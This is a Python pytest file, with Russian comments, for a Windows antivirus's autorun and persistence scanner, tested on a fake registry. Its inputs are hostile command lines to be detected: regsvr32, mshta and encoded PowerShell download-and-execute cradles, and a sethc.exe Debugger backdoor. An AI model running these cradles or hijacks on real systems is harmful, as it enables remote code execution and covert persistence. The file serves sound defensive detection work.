"""Тесты этапа 4: разбор командных строк, места автозапуска (на поддельном реестре), признаки настройки
в вердикте и сквозная проверка на безвредной записи в HKCU\\...\\Run (запись удаляется в конце теста).

Ничего опасного не создаётся: «вредоносные» значения существуют только в словаре FakeRegistry,
а в настоящий реестр пишется одна запись Run на копию лаунчера pytest.exe из временной папки.
"""
import base64
import os
import shutil
import sys
import winreg
from pathlib import Path

import pytest

from avcore import cmdline, files, persistence as P, report
from avcore.config import BUNDLED_RULES
from avcore.db import Database
from avcore.models import Severity
from avcore.signatures import YaraEngine
from avcore.verdict import file_verdict

SYS32 = cmdline.SYSTEM32
UNSIGNED = Path(sys.executable).parent / "pytest.exe"   # безвредный неподписанный PE (лаунчер pip)
MS_TRUST = {"status": "valid", "code": 0, "catalog": True, "ms": True, "signer": "Microsoft Windows",
            "root": "Microsoft Root Certificate Authority 2010", "root_sha1": "", "leaf_sha1": "", "leaf_sha256": ""}
SID = "S-1-5-21-1-2-3-1001"
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"


class FakeRegistry:
    """Реестр в словаре {путь ключа: {имя значения: данные}}; подключи выводятся из путей."""

    def __init__(self, keys: dict, users=()):
        self.keys = {k.lower(): v for k, v in keys.items()}
        self.names = {k.lower(): k for k in keys}
        self._users, self.denied = list(users), []

    def subkeys(self, path):
        pre, out = path.lower() + "\\", {}
        for low, orig in self.names.items():
            if low.startswith(pre):
                name = orig[len(pre):].split("\\")[0]
                out.setdefault(name.lower(), name)
        return list(out.values())

    def values(self, path):
        return list(self.keys.get(path.lower(), {}).items())

    def value(self, path, name=""):
        return self.keys.get(path.lower(), {}).get(name)

    def exists(self, path):
        return path.lower() in self.keys or bool(self.subkeys(path))

    def users(self):
        return self._users

    def profiles(self):
        return [(sid, prof) for sid, _, prof in self._users]


@pytest.fixture
def env(tmp_path):
    db = Database(tmp_path / "av.db")
    engine = YaraEngine([BUNDLED_RULES], tmp_path / "rules.compiled")
    scanner = files.FileScanner(db, engine, quick_filter=False, max_size=50 * 2**20, use_cache=False,
                                dedup_links=False)
    exe = tmp_path / "avtest_tray.exe"
    shutil.copy(UNSIGNED, exe)
    yield scanner, exe
    db.close()


def test_split_normalize_expand(tmp_path):
    d = tmp_path / "My App"
    d.mkdir()
    exe = d / "a b.exe"
    exe.write_bytes(b"MZ")
    assert cmdline.split(f"{exe} -x --y") == (str(exe), "-x --y")          # путь с пробелами без кавычек
    assert cmdline.split(f'"{exe}" /s') == (str(exe), "/s")
    assert cmdline.split(r"C:\No Such\prog.exe -k x") == (r"C:\No Such\prog.exe", "-k x")   # файла нет
    assert cmdline.normalize(r"\SystemRoot\System32\drivers\x.sys") == cmdline.WINDIR + r"\System32\drivers\x.sys"
    assert cmdline.normalize(r"\??\C:\x.sys") == r"C:\x.sys"
    assert cmdline.normalize(r"system32\drivers\x.sys").lower() == os.path.join(SYS32, r"drivers\x.sys").lower()
    assert cmdline.expand(r"%APPDATA%\x", r"C:\Users\other") == r"C:\Users\other\AppData\Roaming\x"
    assert cmdline.find_file("notepad").lower() == os.path.join(SYS32, "notepad.exe").lower()


def test_lolbin_payloads_and_rules():
    target = lambda c: cmdline.parse(c).target.lower()
    assert target(r"%windir%\system32\rundll32.exe /d acproxy.dll,PerformAutochkOperations") == \
        os.path.join(SYS32, "acproxy.dll").lower()
    assert target(r"rundll32.exe C:\Users\x\evil.dll,Start") == r"c:\users\x\evil.dll"
    assert target(r'cmd.exe /c "C:\Users\x\run.vbs"') == r"c:\users\x\run.vbs"
    assert target("cmd.exe /c echo hi > nul") == os.path.join(SYS32, "cmd.exe").lower()   # встроенная команда
    assert target(r"powershell -ExecutionPolicy Bypass -File C:\scripts\a.ps1") == r"c:\scripts\a.ps1"
    assert target(r"wscript.exe //B C:\Users\x\a.js") == r"c:\users\x\a.js"

    p = cmdline.parse(r"regsvr32 /s /n /u /i:http://example.test/x.sct scrobj.dll")
    assert p.target.lower().endswith("scrobj.dll") and sum(pt for pt, _ in p.rules) >= 100
    p = cmdline.parse("mshta.exe \"javascript:a=GetObject('script:http://example.test/y')\"")
    assert any("javascript" in r for _, r in p.rules)

    enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1/a')"
                           .encode("utf-16-le")).decode()
    p = cmdline.parse(f"powershell.exe -NoP -W Hidden -Exec Bypass -enc {enc}")
    assert "DownloadString" in p.decoded
    reasons = " ".join(r for _, r in p.rules)
    for word in ("закодированной", "скачивает", "Invoke-Expression", "скрыто", "политика"):
        assert word in reasons
    assert cmdline.parse(r'"C:\Program Files\App\app.exe" --minimized').rules == []


def test_verdict_extra_ignored_for_microsoft_forced_applied():
    analysis = {"yara": [], "pe": {"valid": True, "rules": [], "features": {}, "trust": MS_TRUST}}
    cmd = os.path.join(SYS32, "cmd.exe")
    assert file_verdict(cmd, b"\0" * 32, b"\0" * 16, None, analysis, extra=[(80, "контекст")]) is None
    v = file_verdict(cmd, b"\0" * 32, b"\0" * 16, None, analysis, forced=[(80, "Debugger у sethc.exe")])
    assert v.severity == Severity.HIGH and v.action == "review" and any("sethc" in r for r in v.reasons)


def fake_registry(exe: Path) -> FakeRegistry:
    cv, nt, ccs = P.CV, P.NT, P.CCS
    return FakeRegistry({
        rf"HKLM\{cv}\Run": {"Tray": f'"{exe}" --tray'},
        rf"HKU\{SID}\{cv}\Run": {"Off": f'"{exe}"'},
        rf"HKU\{SID}\{cv}\Explorer\StartupApproved\Run": {"Off": b"\x03" + b"\0" * 11},     # отключено
        rf"HKLM\{nt}\Winlogon": {"Userinit": r"C:\Windows\system32\userinit.exe,C:\Users\x\evil.exe,",
                                 "Shell": "explorer.exe"},
        rf"HKLM\{nt}\Image File Execution Options\sethc.exe": {"Debugger": "cmd.exe"},
        rf"HKLM\{nt}\Image File Execution Options\notepad.exe": {"GlobalFlag": 0x200},
        rf"HKLM\{nt}\SilentProcessExit\notepad.exe": {"MonitorProcess": r"C:\Users\x\m.exe"},
        rf"{P.HKLM_CLASSES}\exefile\shell\open\command": {"": r'"C:\Users\x\e.exe" "%1" %*'},
        rf"{P.HKLM_CLASSES}\batfile\shell\open\command": {"": '"%1" %*'},                    # стандартная
        rf"HKLM\{nt}\Svchost": {"netsvcs": ["Winmgmt"]},
        rf"{ccs}\Services\EvilSvc": {"Type": 16, "Start": 2, "DisplayName": "Windows Security Service",
                                     "ImagePath": r"C:\Users\x\AppData\Roaming\System32\SecurityHealthService.exe "
                                                  r"-k netsvcs -p -s Winmgmt"},
        rf"{ccs}\Services\Web": {"Type": 16, "Start": 2,
                                 "ImagePath": r'"C:\Program Files\Apache\bin\httpd.exe" -k runservice'},
        rf"{ccs}\Services\Manual": {"Type": 16, "Start": 3, "ImagePath": r"C:\x\manual.exe"},
        rf"{ccs}\Services\Trig": {"Type": 32, "Start": 3, "ImagePath": r"%SystemRoot%\System32\svchost.exe -k netsvcs"},
        rf"{ccs}\Services\Trig\Parameters": {"ServiceDll": r"%SystemRoot%\System32\shell32.dll"},
        rf"{ccs}\Services\Trig\TriggerInfo\0": {"Type": 1},
        rf"{ccs}\Services\mydrv": {"Type": 1, "Start": 1},
        rf"HKLM\{nt}\Windows": {"AppInit_DLLs": r"C:\x\hook.dll", "LoadAppInit_DLLs": 0},
        rf"HKU\{SID}\{cv}\Explorer\User Shell Folders": {"Startup": r"C:\NoSuch\Startup"},
    }, users=[(SID, "tester", r"C:\Users\tester")])


def test_collectors_on_fake_registry(tmp_path):
    c = P.Collector(fake_registry(tmp_path / "t.exe"), admin=False)
    for fn in (c.run_keys, c.logon, c.ifeo, c.image_hijacks, c.services, c.injection, c.startup):
        fn()
    e = {(x.category, x.name): x for x in c.entries}
    assert e[(P.CAT_RUN, "Tray")].enabled and not e[(P.CAT_RUN, "Off")].enabled
    assert e[(P.CAT_RUN, "Off")].user == "tester"
    userinit = [x for x in c.entries if x.name == "Userinit"]
    assert len(userinit) == 2 and not userinit[0].forced and userinit[1].forced[0][0] == 60
    assert e[(P.CAT_IFEO, "sethc.exe → Debugger")].forced[0][0] == 80
    assert e[(P.CAT_IFEO, "notepad.exe → MonitorProcess")].forced[0][0] == 50
    assert e[(P.CAT_HIJACK, "exefile")].forced[0][0] == 70 and (P.CAT_HIJACK, "batfile") not in e
    evil = e[(P.CAT_SERVICE, "EvilSvc")]
    assert {p for p, _ in evil.forced} == {40, 30} and "Windows Security Service" in evil.note
    assert not e[(P.CAT_SERVICE, "Web")].forced                       # «-k runservice» у Apache — не svchost
    assert (P.CAT_SERVICE, "Manual") not in e                          # ручной запуск без триггера
    assert e[(P.CAT_SERVICE, "Trig")].target.lower() == os.path.join(SYS32, "shell32.dll").lower()
    assert e[(P.CAT_DRIVER, "mydrv")].target.lower() == os.path.join(SYS32, r"drivers\mydrv.sys").lower()
    assert not e[(P.CAT_INJECT, "AppInit_DLLs")].enabled
    assert e[(P.CAT_STARTUP, "Startup")].forced[0][0] == 50          # папка автозагрузки перенаправлена


def test_task_xml():
    xml = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Principals><Principal id="Author"><UserId>S-1-5-18</UserId></Principal></Principals>
  <Settings><Hidden>true</Hidden></Settings>
  <Actions Context="Author">
    <Exec><Command>C:\\Users\\x\\AppData\\Local\\upd.exe</Command><Arguments>-q</Arguments></Exec>
    <ComHandler><ClassId>{11111111-2222-3333-4444-555555555555}</ClassId></ComHandler>
  </Actions>
</Task>"""
    ex, com = P.task_entries(r"\Evil", xml, True, lambda clsid: ("InprocServer32", r"%SystemRoot%\System32\shell32.dll"))
    assert ex.target == r"C:\Users\x\AppData\Local\upd.exe" and ex.extra[0][0] == 10 and "S-1-5-18" in ex.note
    assert com.target.lower() == os.path.join(SYS32, "shell32.dll").lower()


def test_wmi_and_bits_entries():
    ns = r"root\subscription"
    e = P.wmi_entry(ns, "CommandLineEventConsumer",
                    {"Name": "Upd", "CommandLineTemplate": r"C:\Users\x\upd.exe -q"}, ["SELECT * FROM __TimerEvent"])
    assert e.enabled and e.forced[0][0] == 60 and e.target == r"C:\Users\x\upd.exe"
    e = P.wmi_entry(ns, "ActiveScriptEventConsumer",
                    {"Name": "s", "ScriptingEngine": "VBScript", "ScriptText": "x = \"iex (iwr http://a)\""}, None)
    assert not e.enabled and sum(p for p, _ in e.forced) >= 70 + 30 + 35
    e = P.wmi_entry(ns, "NTEventLogEventConsumer", {"Name": "SCM Event Log Consumer"}, ["select"])
    assert not e.forced and not e.target

    text = """GUID: {AAAAAAAA-0000-0000-0000-000000000000} DISPLAY: 'upd'
TYPE: DOWNLOAD STATE: SUSPENDED OWNER: PC\\user
NOTIFICATION COMMAND LINE: 'C:\\Windows\\System32\\cmd.exe' '/c C:\\Users\\x\\a.bat'
GUID: {BBBBBBBB-0000-0000-0000-000000000000} DISPLAY: 'clean'
NOTIFICATION COMMAND LINE: none"""
    (b,) = P.bits_entries(text)
    assert b.name == "upd" and b.target == r"C:\Users\x\a.bat" and b.forced[0][0] == 50


def test_startup_folder_with_shortcut(tmp_path, env):
    import pythoncom
    from win32com.shell import shell
    _, exe = env
    folder = tmp_path / "Startup"
    folder.mkdir()
    pythoncom.CoInitialize()
    link = pythoncom.CoCreateInstance(shell.CLSID_ShellLink, None, pythoncom.CLSCTX_INPROC_SERVER, shell.IID_IShellLink)
    link.SetPath(str(exe))
    link.SetArguments("--tray")
    link.QueryInterface(pythoncom.IID_IPersistFile).Save(str(folder / "Tray.lnk"), 0)
    (folder / "run.vbs").write_text("WScript.Echo 1")
    (folder / "desktop.ini").write_text("")
    c = P.Collector(FakeRegistry({}), admin=False)
    c.folder(str(folder), "", "tester")
    got = {x.name: x for x in c.entries}
    assert set(got) == {"Tray.lnk", "run.vbs"}
    assert got["Tray.lnk"].target.lower() == str(exe).lower() and "--tray" in got["Tray.lnk"].command
    assert got["run.vbs"].target == str(folder / "run.vbs")


def test_evaluate(tmp_path, env):
    scanner, exe = env
    cmd = os.path.join(SYS32, "cmd.exe")
    entries = [
        P.Entry(P.CAT_RUN, r"HKLM\...\Run", "Tray", f'"{exe}"', str(exe)),
        P.Entry(P.CAT_IFEO, r"HKLM\...\sethc.exe", "sethc.exe → Debugger", "cmd.exe", cmd, forced=[(80, "Debugger")]),
        P.Entry(P.CAT_TASK, r"\Microsoft\Windows\X", "X", cmd, cmd),
        P.Entry(P.CAT_SERVICE, r"HKLM\...\Gone", "Gone", r"C:\Users\x\gone.exe", r"C:\Users\x\gone.exe",
                forced=[(40, "служба из папки пользователя")]),
        P.Entry(P.CAT_RUN, r"HKLM\...\Run", "Off", f'"{exe}"', str(exe), enabled=False, forced=[(70, "x")]),
        P.Entry(P.CAT_ACCESS, str(exe), "sethc.exe", str(exe), str(exe), must_be_ms=True),
    ]
    findings, skipped, inv, _ = P.evaluate(entries, scanner, workers=2)
    by = {f.title.rsplit(": ", 1)[1]: f for f in findings}
    assert set(by) == {"Tray", "sethc.exe → Debugger", "Gone", "sethc.exe"} and not skipped
    assert by["Tray"].severity == Severity.LOW and any("автоматически" in r for r in by["Tray"].reasons)
    assert by["sethc.exe → Debugger"].severity == Severity.HIGH and by["sethc.exe → Debugger"].action == "review"
    assert any("Файл не найден" in r for r in by["Gone"].reasons)
    assert any("подписан Microsoft" in r for r in by["sethc.exe"].reasons)
    rows = {i["name"]: i for i in inv}
    assert rows["X"]["ms"] and rows["X"]["verdict"] == "" and rows["X"]["signature"].startswith("Microsoft")
    assert rows["Tray"]["signature"] == "нет подписи" and rows["Gone"]["status"] == "файл не найден"
    assert not rows["Off"]["verdict"]     # отключённая запись без признаков файла — не находка


def test_real_hkcu_run_entry(tmp_path, env):
    """Сквозная проверка на настоящем реестре: временная запись HKCU\\...\\Run на безвредный файл."""
    scanner, exe = env
    name = "AVTest_Stage4"
    with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
        winreg.SetValueEx(k, name, 0, winreg.REG_SZ, f'"{exe}" --tray')
    try:
        c = P.Collector(P.LiveRegistry(), admin=False)
        c.run_keys()
        mine = [x for x in c.entries if x.name == name]
        assert len(mine) == 1 and mine[0].location.startswith("HKU\\S-1-")
        findings, _, inv, _ = P.evaluate(mine, scanner, workers=1)
        assert findings and findings[0].module == "autoruns" and inv[0]["sha256"]
    finally:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as k:
            winreg.DeleteValue(k, name)


def test_full_collection_on_this_pc(tmp_path):
    """Все места автозапуска на живой системе: без внутренних ошибок, отчёт строится."""
    db = Database(tmp_path / "av.db")
    try:
        r = P.scan(db, YaraEngine([BUNDLED_RULES], tmp_path / "rules.compiled"), max_size=20 * 2**20, workers=4)
    finally:
        db.close()
    inv = r.inventory["autoruns"]
    cats = {i["category"] for i in inv}
    assert {P.CAT_SERVICE, P.CAT_DRIVER, P.CAT_TASK} <= cats
    assert not [s for s in r.skipped if "внутренняя ошибка" in s.reason]
    assert "Автозапуск (" in report.render_html(r)
